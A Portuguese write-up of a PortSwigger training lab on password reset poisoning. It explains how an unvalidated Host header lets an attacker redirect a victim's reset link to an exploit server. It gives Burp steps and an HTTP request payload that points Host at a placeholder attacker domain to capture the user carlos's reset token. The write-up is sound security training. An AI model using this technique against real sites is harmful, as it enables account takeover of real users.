# Lab 01 — Basic Password Reset Poisoning

**Nível:** Apprentice  
**URL:** https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-basic-password-reset-poisoning  
**Categoria:** Host Header

## Objetivo
Manipular o header Host para capturar o token de reset de senha de carlos via exploit server.

## Vulnerabilidade
O servidor gera o link de reset de senha usando o valor do header `Host` diretamente, sem validação. Ao substituir o `Host` pelo domínio do exploit server e solicitar reset para o usuário carlos, o link enviado por email aponta para o servidor do atacante — o token aparece no access log quando carlos clica no link.

## Passos para resolver
1. Inicie um reset de senha para sua própria conta (`wiener`)
2. Verifique o email recebido — note que o link de reset usa o domínio do header `Host`
3. No Burp, capture a requisição `POST /forgot-password`
4. Envie para o Repeater e altere dois campos: `Host` → `EXPLOIT-SERVER-ID.exploit-server.net` e `username=wiener` → `username=carlos`
5. Envie a requisição
6. Acesse o access log do exploit server — localize a requisição GET com o token de carlos
7. Extraia o token da URL do access log
8. Use o token para acessar o reset de senha de carlos: `GET /forgot-password?temp-forgot-password-token=TOKEN_CAPTURADO`
9. Defina uma nova senha para carlos e faça login

## Payload
```http
POST /forgot-password HTTP/1.1
Host: EXPLOIT-SERVER-ID.exploit-server.net

username=carlos
```

## Por que funciona
O servidor gera o link de reset usando o valor do header `Host`, resultando em:
```
https://EXPLOIT-SERVER-ID.exploit-server.net/forgot-password?temp-forgot-password-token=TOKEN
```

Carlos recebe o email e, ao clicar no link, faz uma requisição para o exploit server. O token aparece na URL da requisição e fica visível no access log do servidor do atacante. Com o token capturado, o atacante redefine a senha de carlos sem precisar de acesso à caixa de email da vítima.
